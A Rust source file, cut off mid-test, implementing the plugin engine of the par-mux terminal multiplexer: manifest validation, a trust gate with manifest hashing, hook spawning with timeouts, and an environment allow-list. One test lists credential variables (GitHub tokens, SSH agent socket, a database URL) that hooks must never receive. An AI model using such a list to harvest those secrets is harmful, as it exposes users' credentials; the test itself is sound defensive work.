//! The plugin tier: manifests under `<state-dir>/par-mux/plugins/<name>/`
//! whose hooks run shell commands when the daemon emits matching control
//! notifications. Everything about a plugin is in its manifest and nothing
//! runs until `plugin install --trust` previews the source and every
//! command — the trust gate the CLI enforces before a file lands in the
//! plugins directory the daemon loads.
//!
//! Dispatch rides `crate::mux::server::broadcast::broadcast_notification`: the notification a
//! client sees is exactly the notification a plugin sees (same emitter,
//! same line), so a plugin cannot drift from the wire. Hook processes run
//! detached with a per-hook timeout and a daemon-wide concurrency cap; a
//! slow or stuck plugin drops its events, it never stalls the daemon.

use parking_lot::{Mutex, RwLock};
use std::path::{Path, PathBuf};
use std::sync::{Arc, OnceLock};

use serde::{Deserialize, Serialize};

/// The manifest file every plugin directory carries.
pub const MANIFEST_NAME: &str = "par-mux-plugin.toml";

/// Hook events a manifest may name — the stable, meaningful slice of the
/// wire notifications (the emitter's own spellings).
pub const HOOK_EVENTS: &[&str] = &[
    "session-changed",
    "session-renamed",
    "sessions-changed",
    "window-add",
    "window-close",
    "window-renamed",
    "layout-change",
    "pane-exited",
    "pane-respawned",
    "pane-title-changed",
    "agent-state-changed",
    "agent-released",
    "notification",
    "config-changed",
];

/// The default and maximum hook timeout.
const HOOK_TIMEOUT_MS: u64 = 3_000;

/// At most this many hook processes run at once, and each loaded plugin is
/// guaranteed an equal share of them (at least one). A plugin goes beyond its
/// share only into slots no other plugin's unused share claims; past that the
/// event drops with a warning — a flooding plugin loses its own events, the
/// daemon keeps serving. With more plugins than slots the total still limits.
const MAX_RUNNING_HOOKS: usize = 8;

/// `par-mux-plugin.toml`.
#[derive(Debug, Clone, PartialEq, Eq, Deserialize, Serialize)]
pub struct PluginManifest {
    /// The plugin's name — must equal its directory name.
    pub name: String,
    /// A version string, shown by `plugin list`.
    pub version: String,
    /// One line on what the plugin does, shown in the install preview.
    #[serde(default)]
    pub description: String,
    /// Environment variable NAMES the plugin's hooks request from the
    /// daemon's own environment — names only, never values. The trust
    /// preview shows the request; a name the daemon was not started with
    /// stays absent (IMP-001).
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub env: Vec<String>,
    /// The hooks: which events run which commands.
    #[serde(rename = "hook")]
    pub hooks: Vec<Hook>,
}

/// One `[[hook]]` entry.
#[derive(Debug, Clone, PartialEq, Eq, Deserialize, Serialize)]
pub struct Hook {
    /// An event from [`HOOK_EVENTS`].
    pub event: String,
    /// The shell command line the event runs. The emitted line is exposed
    /// as `$PAR_MUX_EVENT_LINE`, the event name as `$PAR_MUX_EVENT`.
    pub command: String,
    /// Kill the hook after this many milliseconds (1..=60000; default
    /// 3000).
    #[serde(
        rename = "timeout-ms",
        default,
        skip_serializing_if = "Option::is_none"
    )]
    pub timeout_ms: Option<u64>,
}

impl Hook {
    /// The effective timeout, defaulted and clamped.
    pub fn effective_timeout_ms(&self) -> u64 {
        self.timeout_ms.unwrap_or(HOOK_TIMEOUT_MS).clamp(1, 60_000)
    }
}

/// Whether `name` is one plain directory name: letters, digits, dashes,
/// dots, and underscores, starting with a letter or digit, and never a
/// dot-run or a parent-directory spelling. A plugin's directory is always
/// `plugins/<name>`, so any other shape could reach outside it.
pub fn validate_plugin_name(name: &str) -> Result<(), String> {
    let plain = name
        .chars()
        .next()
        .is_some_and(|ch| ch.is_ascii_alphanumeric())
        && name
            .chars()
            .all(|ch| ch.is_ascii_alphanumeric() || matches!(ch, '-' | '_' | '.'))
        && !name.contains("..");
    if plain {
        Ok(())
    } else {
        Err(format!(
            "plugin names are letters, digits, dashes, dots, and underscores, start with a \
             letter or digit, and never contain \"..\": {name:?}"
        ))
    }
}

/// Parse and validate a manifest: the name is a safe directory name, every
/// hook names a known event, no command is empty, timeouts are in range.
pub fn parse_manifest(text: &str) -> Result<PluginManifest, String> {
    // The parse error quotes the offending source line, escapes and all.
    let manifest: PluginManifest = toml::from_str(text)
        .map_err(|err| crate::mux::strip_controls_keeping_lines(&format!("manifest: {err}")))?;
    validate_plugin_name(&manifest.name)?;
    if manifest.version.is_empty() {
        return Err("plugin version is required".to_string());
    }
    // PT-006: version, description, and hook commands are free text that
    // reach the operator's terminal (the install preview, `plugin list`,
    // the daemon log) — refuse a manifest that carries control or
    // bidi-spoofing characters rather than rendering it inert later.
    for (field, value) in [
        ("version", &manifest.version),
        ("description", &manifest.description),
    ] {
        if crate::mux::strip_controls(value) != value.as_str() {
            return Err(format!(
                "plugin {field} carries control or bidi-spoofing characters"
            ));
        }
    }
    for hook in &manifest.hooks {
        if crate::mux::strip_controls(&hook.command) != hook.command {
            return Err(format!(
                "the {:?} hook command carries control or bidi-spoofing characters",
                hook.event
            ));
        }
    }
    if manifest.hooks.is_empty() {
        return Err("a plugin declares at least one [[hook]]".to_string());
    }
    if manifest.env.len() > 32 {
        return Err("a plugin requests at most 32 environment names".to_string());
    }
    for name in &manifest.env {
        let valid = name
            .chars()
            .next()
            .is_some_and(|c| c.is_ascii_alphabetic() || c == '_')
            && name
                .chars()
                .skip(1)
                .all(|c| c.is_ascii_alphanumeric() || c == '_');
        if !valid {
            return Err(format!(
                "plugin env requests the invalid variable name {name:?} (want [A-Za-z_][A-Za-z0-9_]*)"
            ));
        }
    }
    for hook in &manifest.hooks {
        if !HOOK_EVENTS.contains(&hook.event.as_str()) {
            return Err(format!(
                "unknown hook event {:?} (known: {})",
                hook.event,
                HOOK_EVENTS.join(", ")
            ));
        }
        if hook.command.trim().is_empty() {
            return Err(format!("the {:?} hook has an empty command", hook.event));
        }
        if let Some(timeout) = hook.timeout_ms {
            if !(1..=60_000).contains(&timeout) {
                return Err(format!(
                    "the {:?} hook's timeout-ms must be 1..=60000: {timeout}",
                    hook.event
                ));
            }
        }
    }
    Ok(manifest)
}

/// One installed plugin: its directory and parsed manifest.
#[derive(Debug)]
pub struct LoadedPlugin {
    /// The installed plugin's directory.
    pub dir: PathBuf,
    /// Its parsed manifest.
    pub manifest: PluginManifest,
}

/// The engine the daemon loads and the broadcaster consults.
#[derive(Debug, Default)]
pub struct PluginEngine {
    plugins: Vec<LoadedPlugin>,
    /// Running hook children. Guarded because dispatch fires from broadcast
    /// paths on many threads.
    running: Mutex<Vec<RunningHook>>,
}

/// One tracked hook child.
#[derive(Debug)]
struct RunningHook {
    child: std::process::Child,
    deadline: std::time::Instant,
    /// The plugin it counts against.
    plugin: String,
    label: String,
}

impl PluginEngine {
    /// Load every trusted, valid plugin under `dir` (missing dir = empty
    /// engine). Trusted means `plugin install --trust` recorded it in
    /// `installed.json` and, when that record pins a manifest digest, the
    /// manifest on disk still hashes to it; a directory dropped in by hand or
    /// a manifest edited after trust is skipped with a warning, so the trust
    /// preview cannot be bypassed. An invalid manifest warns and skips, never
    /// failing the daemon.
    pub fn load(dir: &Path) -> Arc<Self> {
        let mut plugins = Vec::new();
        let entries = match std::fs::read_dir(dir) {
            Ok(entries) => entries,
            Err(_) => return Arc::new(Self::default()),
        };
        let records = match read_installations(dir) {
            Ok(records) => records,
            Err(err) => {
                log::warn!("par-mux: no plugin is trusted: {err}");
                Vec::new()
            }
        };
        for entry in entries.flatten() {
            // No plugin name starts with a dot: the installer's lock and
            // scratch directories do.
            if entry.file_name().to_string_lossy().starts_with('.') {
                continue;
            }
            let path = entry.path().join(MANIFEST_NAME);
            let name = entry.file_name().to_string_lossy().into_owned();
            // The record comes first: nothing untrusted is read.
            let Some(record) = records.iter().find(|record| record.name == name) else {
                if path.symlink_metadata().is_ok() {
                    log::warn!(
                        "par-mux: plugin {} skipped: not installed through `plugin install \
                         --trust` (no entry in installed.json)",
                        entry.path().display()
                    );
                }
                continue;
            };
            let text = match crate::mux::config::read_config_text(&path) {
                Ok(text) => text,
                Err(err) => {
                    log::warn!("par-mux: plugin {} skipped: {err}", entry.path().display());
                    continue;
                }
            };
            match &record.manifest_sha256 {
                Some(pinned) if *pinned != manifest_digest(&text) => {
                    log::warn!(
                        "par-mux: plugin {} skipped: its manifest changed after it was trusted \
                         (re-run `par-mux plugin update {name} --trust`)",
                        entry.path().display()
                    );
                    continue;
                }
                None => log::warn!(
                    "par-mux: plugin {name} loaded from a record with no manifest pin (installed \
                     by an older par-mux); `par-mux plugin update {name} --trust` pins it"
                ),
                Some(_) => {}
            }
            match parse_manifest(&text) {
                Ok(manifest) if manifest.name == name => {
                    log::info!(
                        "par-mux: plugin {name} v{} loaded ({} hooks)",
                        crate::mux::strip_controls(&manifest.version),
                        manifest.hooks.len()
                    );
                    plugins.push(LoadedPlugin {
                        dir: entry.path(),
                        manifest,
                    });
                }
                Ok(manifest) => log::warn!(
                    "par-mux: plugin {} skipped: manifest name {:?} != directory name",
                    entry.path().display(),
                    manifest.name
                ),
                Err(err) => log::warn!("par-mux: plugin {} skipped: {err}", entry.path().display()),
            }
        }
        Arc::new(Self {
            plugins,
            running: Mutex::new(Vec::new()),
        })
    }

    /// The loaded plugins (`plugin list` reads this shape).
    pub fn plugins(&self) -> &[LoadedPlugin] {
        &self.plugins
    }

    /// Run the hooks matching `event_name` with `line` (the emitted wire
    /// line). Best-effort: spawn failures and a full concurrency budget
    /// drop the event with a warning.
    pub fn dispatch(&self, event_name: &str, line: &str) {
        for plugin in &self.plugins {
            for hook in &plugin.manifest.hooks {
                if hook.event != event_name {
                    continue;
                }
                self.spawn(plugin, hook, line);
            }
        }
    }

    fn spawn(&self, plugin: &LoadedPlugin, hook: &Hook, line: &str) {
        {
            let mut running = self.running.lock();
            // Reap finished children first so the budget counts live ones.
            // PT-046: a non-success exit is logged, never dropped silently
            // — a missing command surfaces as the shell's 127 here.
            running.retain_mut(|hook| match hook.child.try_wait() {
                Ok(Some(status)) => {
                    if !status.success() {
                        log::warn!("par-mux: {} failed: {status}", hook.label);
                    }
                    false
                }
                Ok(None) | Err(_) => true,
            });
            let share = (MAX_RUNNING_HOOKS / self.plugins.len().max(1)).max(1);
            let held = |name: &str| running.iter().filter(|hook| hook.plugin == name).count();
            let own = held(&plugin.manifest.name);
            let owed: usize = self
                .plugins
                .iter()
                .filter(|other| other.manifest.name != plugin.manifest.name)
                .map(|other| share.saturating_sub(held(&other.manifest.name)))
                .sum();
            if running.len() >= MAX_RUNNING_HOOKS
                || (own >= share && running.len() + owed >= MAX_RUNNING_HOOKS)
            {
                log::warn!(
                    "par-mux: plugin {} dropped a {:?} event: it runs {own} hooks (share {share}) \
                     and {} of {MAX_RUNNING_HOOKS} run in all, {owed} of the rest held for others",
                    plugin.manifest.name,
                    hook.event,
                    running.len()
                );
                return;
            }
            let mut command = hook_command(&hook.command);
            apply_hook_env(
                &mut command,
                std::env::vars_os(),
                &hook.event,
                line,
                &plugin.manifest.env,
            );
            command
                .stdin(std::process::Stdio::null())
                .stdout(std::process::Stdio::null())
                .stderr(std::process::Stdio::null());
            match command.spawn() {
                Ok(child) => {
                    running.push(RunningHook {
                        child,
                        deadline: std::time::Instant::now()
                            + std::time::Duration::from_millis(hook.effective_timeout_ms()),
                        plugin: plugin.manifest.name.clone(),
                        label: format!("plugin {} hook {:?}", plugin.manifest.name, hook.event),
                    });
                    // A tracked child needs the cadence worker's short tick,
                    // and the worker sleeps between passes: wake it (IMP-004).
                    crate::mux::background::wake();
                }
                Err(err) => {
                    log::warn!(
                        "par-mux: plugin {} hook {:?} failed to spawn: {err}",
                        plugin.manifest.name,
                        hook.event
                    );
                }
            }
        }
    }

    /// How many hook children are tracked. The cadence worker keeps its
    /// short tick while any is: each has a kill deadline, and one that
    /// exits on its own is collected on the next pass.
    pub fn hooks_running(&self) -> usize {
        self.running.lock().len()
    }

    /// Kill every hook past its deadline. Cheap; called from the accept
    /// loop's idle tick.
    pub fn reap_expired(&self) {
        let mut running = self.running.lock();
        running.retain_mut(|hook| {
            let RunningHook {
                child,
                deadline,
                label,
                ..
            } = hook;
            if std::time::Instant::now() >= *deadline {
                // PT-046: the timeout kill is logged like any other
                // failure, naming the hook that was killed.
                log::warn!("par-mux: {label} timed out; killed at its deadline");
                kill_hook(child);
                return false;
            }
            // PT-046: a non-success exit is logged, never dropped
            // silently — a missing command surfaces as the shell's 127.
            match child.try_wait() {
                Ok(Some(status)) => {
                    if !status.success() {
                        log::warn!("par-mux: {label} failed: {status}");
                    }
                    false
                }
                Ok(None) | Err(_) => true,
            }
        });
    }
}

/// Kill a running hook and everything it started: on Unix the hook leads its
/// own process group, signalled before the leader is reaped so the group id
/// cannot have been reused.
fn kill_hook(child: &mut std::process::Child) {
    #[cfg(unix)]
    if let Ok(pgid) = libc::pid_t::try_from(child.id()) {
        // SAFETY: killpg(2) on the group of a child not yet reaped.
        unsafe {
            libc::killpg(pgid, libc::SIGKILL);
        }
    }
    let _ = child.kill();
    let _ = child.wait();
}

impl PluginEngine {
    /// Kill every hook still running: the daemon is stopping, or a reload is
    /// replacing this engine and nothing would enforce the deadlines.
    pub fn kill_running(&self) {
        for RunningHook { child, label, .. } in &mut *self.running.lock() {
            if matches!(child.try_wait(), Ok(None)) {
                log::warn!("par-mux: {label} killed: the daemon stopped or reloaded plugins");
                kill_hook(child);
            }
        }
        self.running.lock().clear();
    }
}

impl Drop for PluginEngine {
    fn drop(&mut self) {
        self.kill_running();
    }
}

/// [`PluginEngine::kill_running`] on the loaded engine.
pub fn kill_running_hooks() {
    if let Some(engine) = engine_slot().read().clone() {
        engine.kill_running();
    }
}

/// A hook's environment: an allow-list of the daemon's own environment
/// (IMP-001: a deny-list cannot keep up with credential names — a plugin
/// is third-party code whose preview shows commands, not variables), plus
/// every name the manifest explicitly requests (the request rode the
/// trust preview), plus the two event variables. A requested name the
/// daemon was not started with stays absent.
fn apply_hook_env(
    command: &mut std::process::Command,
    parent_env: impl Iterator<Item = (std::ffi::OsString, std::ffi::OsString)>,
    event: &str,
    line: &str,
    requested: &[String],
) {
    command.env_clear();
    for (name, value) in parent_env {
        let name = name.to_string_lossy();
        if hook_env_allowed(&name) || requested.iter().any(|want| want == &name) {
            command.env(name.into_owned(), value);
        }
    }
    command
        .env("PAR_MUX_EVENT", event)
        .env("PAR_MUX_EVENT_LINE", line);
}

/// The allow-list behind [`apply_hook_env`]: the names a shell and its
/// toolchain need, plus every `LC_*` locale spelling. Everything else —
/// tokens, service URLs, agent and ssh sockets — stays out.
fn hook_env_allowed(name: &str) -> bool {
    #[cfg(unix)]
    const SHELL_ENV: &[&str] = &[
        "PATH", "HOME", "USER", "LOGNAME", "SHELL", "TERM", "TMPDIR", "LANG",
    ];
    #[cfg(windows)]
    const SHELL_ENV: &[&str] = &[
        "PATH",
        "HOME",
        "USER",
        "USERPROFILE",
        "HOMEPATH",
        "ComSpec",
        "SystemRoot",
        "TEMP",
        "TMP",
        "PATHEXT",
        "APPDATA",
        "LOCALAPPDATA",
        "TERM",
    ];
    name.starts_with("LC_") || SHELL_ENV.contains(&name)
}

/// The shell a hook command line runs through: POSIX sh, the daemon's
/// every other ported command's contract; cmd's `/d /c` on Windows.
fn hook_command(command_line: &str) -> std::process::Command {
    #[cfg(unix)]
    {
        use std::os::unix::process::CommandExt as _;
        let mut command = std::process::Command::new("/bin/sh");
        command.arg("-c").arg(command_line).process_group(0);
        command
    }
    #[cfg(windows)]
    {
        let shell =
            std::env::var_os("ComSpec").unwrap_or_else(|| r"C:\Windows\System32\cmd.exe".into());
        let mut command = std::process::Command::new(shell);
        command.arg("/d").arg("/c").arg(command_line);
        command
    }
}

/// The wire name of a notification — the emitter's own first token, so
/// plugin events can never drift from what clients see.
pub fn event_name(
    notification: &par_term_emu_core::tmux_control::TmuxNotification,
) -> Option<String> {
    let emitted = crate::mux::emit::emit(notification);
    let first = emitted.split_whitespace().next()?;
    let name = first.strip_prefix('%')?;
    HOOK_EVENTS.contains(&name).then(|| name.to_string())
}

/// The daemon's loaded engine. One per process — par-mux runs one daemon
/// per socket, and the broadcast paths reach this from every thread.
static ENGINE: OnceLock<RwLock<Option<Arc<PluginEngine>>>> = OnceLock::new();

fn engine_slot() -> &'static RwLock<Option<Arc<PluginEngine>>> {
    ENGINE.get_or_init(|| RwLock::new(None))
}

/// The directory the engine loaded from — remembered so `reload_engine`
/// can re-load without threading the state path through `Ctx`.
static LOADED_DIR: OnceLock<Mutex<Option<PathBuf>>> = OnceLock::new();

fn loaded_dir_slot() -> &'static Mutex<Option<PathBuf>> {
    LOADED_DIR.get_or_init(|| Mutex::new(None))
}

/// Load the engine from `dir` and install it (daemon startup).
pub fn set_engine_from(dir: PathBuf) {
    let engine = PluginEngine::load(&plugins_dir(&dir));
    *loaded_dir_slot().lock() = Some(dir);
    *engine_slot().write() = Some(engine);
}

/// Re-load from the same directory (`reload-config`): an installed or
/// removed plugin takes effect without a daemon restart.
pub fn reload_engine() {
    let dir = loaded_dir_slot().lock().clone();
    if let Some(dir) = dir {
        let engine = PluginEngine::load(&plugins_dir(&dir));
        *engine_slot().write() = Some(engine);
    }
}

/// Install `engine` directly (tests).
pub fn set_engine(engine: Arc<PluginEngine>) {
    *engine_slot().write() = Some(engine);
}

/// Swap in an engine and return the previous one (tests).
#[cfg(all(test, unix))]
pub(crate) fn swap_engine(engine: Option<Arc<PluginEngine>>) -> Option<Arc<PluginEngine>> {
    std::mem::replace(&mut *engine_slot().write(), engine)
}

/// The broadcaster's dispatch: no engine or no matching hook is a no-op so
/// the un-plugged daemon pays one RwLock read per notification.
pub fn dispatch_notification(notification: &par_term_emu_core::tmux_control::TmuxNotification) {
    let Some(engine) = engine_slot().read().clone() else {
        return;
    };
    let emitted = crate::mux::emit::emit(notification);
    let Some(first) = emitted.split_whitespace().next() else {
        return;
    };
    let Some(name) = first.strip_prefix('%') else {
        return;
    };
    if HOOK_EVENTS.contains(&name) {
        engine.dispatch(name, &emitted);
    }
}

/// Kill expired hooks across the loaded engine (the cadence worker calls
/// this on every pass; cheap when nothing runs).
pub fn reap_expired_hooks() {
    if let Some(engine) = engine_slot().read().clone() {
        engine.reap_expired();
    }
}

/// How many plugin hook children are tracked, 0 with no engine loaded.
pub(crate) fn hooks_running() -> usize {
    engine_slot()
        .read()
        .as_ref()
        .map_or(0, |engine| engine.hooks_running())
}

/// Where the daemon's plugins live: `plugins/` beside the state file (the
/// same `par-mux` directory `agent-patterns/` lives in).
pub fn plugins_dir(par_mux_dir: &Path) -> PathBuf {
    par_mux_dir.join("plugins")
}

/// The `plugin install` registry entry, `plugins/installed.json`.
#[derive(Debug, Clone, PartialEq, Eq, Deserialize, Serialize)]
pub struct InstallationRecord {
    /// The installed plugin's name (its directory).
    pub name: String,
    /// The version recorded at install time.
    pub version: String,
    /// Where the plugin came from (a path or git URL, verbatim).
    pub source: String,
    /// Unix ms at install time.
    pub installed_unix_ms: u64,
    /// SHA-256 of the manifest text the user previewed and trusted. The
    /// daemon loads the plugin only while the manifest on disk still hashes
    /// to it. Absent on a record an older par-mux wrote.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub manifest_sha256: Option<String>,
}

/// The lowercase hex SHA-256 of a manifest's text — the value `plugin install
/// --trust` pins and the loader re-checks.
pub fn manifest_digest(text: &str) -> String {
    use sha2::{Digest, Sha256};
    Sha256::digest(text.as_bytes())
        .iter()
        .map(|byte| format!("{byte:02x}"))
        .collect()
}

/// Read `installed.json` under `plugins_dir` (absent = empty).
pub fn read_installations(plugins_dir: &Path) -> Result<Vec<InstallationRecord>, String> {
    let path = plugins_dir.join("installed.json");
    let text = match crate::mux::config::read_config_text(&path) {
        Ok(text) => text,
        Err(err) if err.kind() == std::io::ErrorKind::NotFound => return Ok(Vec::new()),
        Err(err) => return Err(format!("{}: {err}", path.display())),
    };
    serde_json::from_str(&text).map_err(|err| format!("{}: {err}", path.display()))
}

/// Write `installed.json` (the installer owns every write). The state
/// tree's owner-only posture (PM-028): directories 0700 whatever the
/// umask, the record file 0600 — it carries hook commands and trust pins.
pub fn write_installations(
    plugins_dir: &Path,
    records: &[InstallationRecord],
) -> Result<(), String> {
    crate::mux::persist::create_private_dir_all(plugins_dir)
        .map_err(|err| format!("{}: {err}", plugins_dir.display()))?;
    let path = plugins_dir.join("installed.json");
    let mut temp = path.clone().into_os_string();
    temp.push(format!(".tmp-{}", std::process::id()));
    let temp = PathBuf::from(temp);
    let body = serde_json::to_string_pretty(records).expect("installation records serialize");
    {
        #[cfg(unix)]
        {
            use std::os::unix::fs::OpenOptionsExt;
            std::fs::OpenOptions::new()
                .write(true)
                .create(true)
                .truncate(true)
                .mode(0o600)
                .open(&temp)
        }
        #[cfg(not(unix))]
        {
            std::fs::OpenOptions::new()
                .write(true)
                .create(true)
                .truncate(true)
                .open(&temp)
        }
    }
    .and_then(|mut file| std::io::Write::write_all(&mut file, body.as_bytes()))
    .map_err(|err| format!("{}: {err}", temp.display()))?;
    std::fs::rename(&temp, &path).map_err(|err| format!("{}: {err}", path.display()))
}

/// cap: Bytes one plugin install copies into the state dir.
const MAX_PLUGIN_BYTES: u64 = 256 * 1024 * 1024;
/// cap: Files and directories one plugin install copies.
const MAX_PLUGIN_ENTRIES: usize = 10_000;

/// What is left of one install's budget.
struct CopyBudget {
    bytes: u64,
    entries: usize,
}

/// Copy a plugin source tree into the state tree with the owner-only
/// posture (PM-028): directories 0700 whatever the umask, files 0600, or 0700
/// when the source has the owner execute bit. No group, other, setuid or
/// setgid bit is copied; a plain `fs::copy` preserves the source's mode.
///
/// The source is third-party content, so only regular files and directories
/// are copied, streamed, within the entry and byte limits. A symlink is
/// followed only to a regular file inside the source; anything else is
/// refused by name, and a refused copy leaves nothing behind.
pub fn copy_tree_private(from: &Path, to: &Path) -> Result<(), String> {
    let root = from
        .canonicalize()
        .map_err(|err| format!("{}: {err}", from.display()))?;
    let mut budget = CopyBudget {
        bytes: MAX_PLUGIN_BYTES,
        entries: MAX_PLUGIN_ENTRIES,
    };
    let existed = to.exists();
    let copied = copy_dir(&root, &root, to, &mut budget);
    if copied.is_err() && !existed {
        let _ = std::fs::remove_dir_all(to);
    }
    copied
}

fn copy_dir(root: &Path, from: &Path, to: &Path, budget: &mut CopyBudget) -> Result<(), String> {
    let named = |path: &Path, what: String| format!("{}: {what}", path.display());
    crate::mux::persist::create_private_dir_all(to).map_err(|err| named(to, err.to_string()))?;
    for entry in std::fs::read_dir(from).map_err(|err| named(from, err.to_string()))? {
        let entry = entry.map_err(|err| named(from, err.to_string()))?;
        let source = entry.path();
        let target = to.join(entry.file_name());
        budget.entries = budget.entries.checked_sub(1).ok_or_else(|| {
            named(
                &source,
                format!("the plugin holds more than {MAX_PLUGIN_ENTRIES} entries"),
            )
        })?;
        let kind = entry
            .file_type()
            .map_err(|err| named(&source, err.to_string()))?;
        if kind.is_dir() {
            copy_dir(root, &source, &target, budget)?;
            continue;
        }
        let file = if kind.is_symlink() {
            let resolved = source
                .canonicalize()
                .map_err(|err| named(&source, format!("broken symlink: {err}")))?;
            if !resolved.starts_with(root) {
                return Err(named(&source, "symlink leaves the plugin source".into()));
            }
            resolved
        } else {
            source.clone()
        };
        let metadata =
            std::fs::symlink_metadata(&file).map_err(|err| named(&source, err.to_string()))?;
        if !metadata.is_file() {
            return Err(named(&source, "not a regular file".into()));
        }
        copy_file(&file, &target, budget).map_err(|what| named(&source, what))?;
    }
    Ok(())
}

fn copy_file(from: &Path, to: &Path, budget: &mut CopyBudget) -> Result<(), String> {
    use std::io::Read as _;

    let source = std::fs::File::open(from).map_err(|err| err.to_string())?;
    let mut options = std::fs::OpenOptions::new();
    options.write(true).create(true).truncate(true);
    #[cfg(unix)]
    {
        use std::os::unix::fs::OpenOptionsExt;
        use std::os::unix::fs::PermissionsExt;
        let metadata = source.metadata().map_err(|err| err.to_string())?;
        options.mode(0o600 | (metadata.permissions().mode() & 0o100));
    }
    let mut target = options.open(to).map_err(|err| err.to_string())?;
    // One byte past the budget tells a file that fits from one that does not.
    let copied = std::io::copy(&mut source.take(budget.bytes + 1), &mut target)
        .map_err(|err| err.to_string())?;
    budget.bytes = budget
        .bytes
        .checked_sub(copied)
        .ok_or_else(|| format!("the plugin is larger than {MAX_PLUGIN_BYTES} bytes"))?;
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;

    fn manifest_text(name: &str, event: &str, command: &str) -> String {
        format!(
            "name = \"{name}\"\nversion = \"1\"\ndescription = \"test\"\n[[hook]]\nevent = \"{event}\"\ncommand = \"{command}\"\n"
        )
    }

    #[cfg(unix)]
    fn expired(child: std::process::Child) -> RunningHook {
        RunningHook {
            child,
            deadline: std::time::Instant::now(),
            plugin: "p".to_string(),
            label: "hook".to_string(),
        }
    }

    /// The deadline kill reaches the command the hook's shell started, not
    /// only the shell.
    #[cfg(unix)]
    #[test]
    fn a_hook_past_its_deadline_takes_its_commands_with_it() {
        let dir = tempfile::tempdir().expect("temp dir");
        let pidfile = dir.path().join("pid");
        let command = format!("sleep 20 & echo $! > {}; wait", pidfile.display());
        let engine = PluginEngine::default();
        let mut child = hook_command(&command).spawn().expect("hook spawns");
        let deadline = std::time::Instant::now() + std::time::Duration::from_secs(10);
        let pid: libc::pid_t = loop {
            let text = std::fs::read_to_string(&pidfile).unwrap_or_default();
            if let Ok(pid) = text.trim().parse() {
                break pid;
            }
            if std::time::Instant::now() > deadline {
                let _ = child.kill();
                panic!("the hook never started its command");
            }
            std::thread::sleep(std::time::Duration::from_millis(10));
        };
        engine.running.lock().push(expired(child));
        engine.reap_expired();
        // SAFETY: signal 0 only asks whether the process exists.
        while unsafe { libc::kill(pid, 0) } == 0 {
            assert!(
                std::time::Instant::now() < deadline,
                "the hook's command outlived its deadline"
            );
            std::thread::sleep(std::time::Duration::from_millis(10));
        }
    }

    /// A reload replaces the engine and nothing would then enforce the old
    /// hooks' deadlines, so dropping it kills them.
    #[cfg(unix)]
    #[test]
    fn dropping_the_engine_kills_its_running_hooks() {
        let engine = PluginEngine::default();
        let child = hook_command("sleep 20").spawn().expect("hook spawns");
        let pid = libc::pid_t::try_from(child.id()).expect("pid");
        engine.running.lock().push(expired(child));
        drop(engine);
        // SAFETY: signal 0 only asks whether the process exists.
        assert_ne!(unsafe { libc::kill(pid, 0) }, 0, "the hook outlived it");
    }

    #[test]
    fn manifests_validate_events_and_timeouts() {
        assert!(parse_manifest(&manifest_text("ok", "pane-exited", "true")).is_ok());
        let missing_version = "name = \"x\"\n[[hook]]\nevent = \"exit\"\ncommand = \"true\"\n";
        assert!(parse_manifest(missing_version).is_err());
        assert!(parse_manifest(&manifest_text("x", "output", "true")).is_err());
        assert!(parse_manifest(&manifest_text("x", "pane-exited", "  ")).is_err());
        let timed = "name = \"x\"\nversion = \"1\"\n[[hook]]\nevent = \"pane-exited\"\ncommand = \"true\"\ntimeout-ms = 99999\n";
        assert!(parse_manifest(timed).is_err());
        assert_eq!(
            parse_manifest(&manifest_text("x", "pane-exited", "true"))
                .unwrap()
                .hooks[0]
                .effective_timeout_ms(),
            3_000
        );
    }

    /// A plugin name is one directory name under `plugins/`: dot-runs,
    /// hidden names, and parent-directory spellings are refused.
    #[test]
    fn plugin_names_are_one_plain_directory_name() {
        for name in ["bell", "a", "my-plugin_2", "v1.0"] {
            validate_plugin_name(name).unwrap_or_else(|err| panic!("{name:?}: {err}"));
        }
        for name in [
            "", ".", "..", "...", ".hidden", "a..b", "a/b", "a\\b", "bell ",
        ] {
            assert!(
                validate_plugin_name(name).is_err(),
                "{name:?} must be refused"
            );
        }
    }

    /// IMP-001: a hook's environment is an ALLOW-LIST of the daemon's
    /// launch environment — the shell toolchain names survive, every
    /// credential-shaped name (the repro's token variables, service URLs,
    /// agent and ssh sockets) and every multiplexer name is absent. The
    /// two event variables always arrive; a manifest `env` request passes
    /// the named variable's value and leaves an unset name absent.
    #[test]
    fn a_hook_env_is_the_allow_list_plus_requested_names() {
        let hostile = [
            "GH_TOKEN",
            "GITHUB_TOKEN",
            "ARTIFACTS_DB_URL",
            "SSH_AUTH_SOCK",
            "CLAUDE_CODE_SESSION_ID",
            "CLAUDECODE",
            "PAR_MUX_SOCKET",
            "PAR_MUX_CONTROL_SOCKET",
            "RTDB_TOKEN",
        ];
        let parent = hostile
            .iter()
            .map(|name| (*name, "secret"))
            .chain([
                ("PATH", "/usr/bin"),
                ("HOME", "/home/u"),
                ("TERM", "xterm-256color"),
                ("LC_ALL", "en_US.UTF-8"),
                ("MY_TOOL_TOKEN", "requested-value"),
            ])
            .map(|(name, value)| {
                (
                    std::ffi::OsString::from(name),
                    std::ffi::OsString::from(value),
                )
            });
        let mut command = std::process::Command::new("true");

        apply_hook_env(
            &mut command,
            parent,
            "sessions-changed",
            "%sessions-changed",
            &["MY_TOOL_TOKEN".to_string()],
        );

        let envs: std::collections::HashMap<_, _> = command
            .get_envs()
            .map(|(name, value)| {
                (
                    name.to_string_lossy().into_owned(),
                    value.map(|v| v.to_string_lossy().into_owned()),
                )
            })
            .collect();
        for name in hostile {
            assert!(
                !envs.contains_key(name),
                "{name} must not reach the hook env"
            );
        }
        for (name, want) in [
            ("PATH", "/usr/bin"),
            ("HOME", "/home/u"),
            ("TERM", "xterm-256color"),
            ("LC_ALL", "en_US.UTF-8"),
        ] {
            assert_eq!(
                envs.get(name).and_then(Option::as_deref),
                Some(want),
                "{name} must survive the allow-list"
            );
        }
        assert_eq!(envs["PAR_MUX_EVENT"].as_deref(), Some("sessions-changed"));
        assert_eq!(
            envs["PAR_MUX_EVENT_LINE"].as_deref(),
            Some("%sessions-changed")
        );
        // The manifest's explicit request rides through with its value.
        assert_eq!(envs["MY_TOOL_TOKEN"].as_deref(), Some("requested-value"));
    }

    /// A manifest `env` request is names-only and shape-checked; the trust
    /// preview is where the user reads it.
    #[test]
    fn manifest_env_requests_are_names_only_and_shape_checked() {
        let manifest = parse_manifest(
            "name = \"p\"\nversion = \"1\"\nenv = [\"MY_TOOL_TOKEN\", \"CI\"]\n[[hook]]\nevent = \"notification\"\ncommand = \"true\"\n",
        )
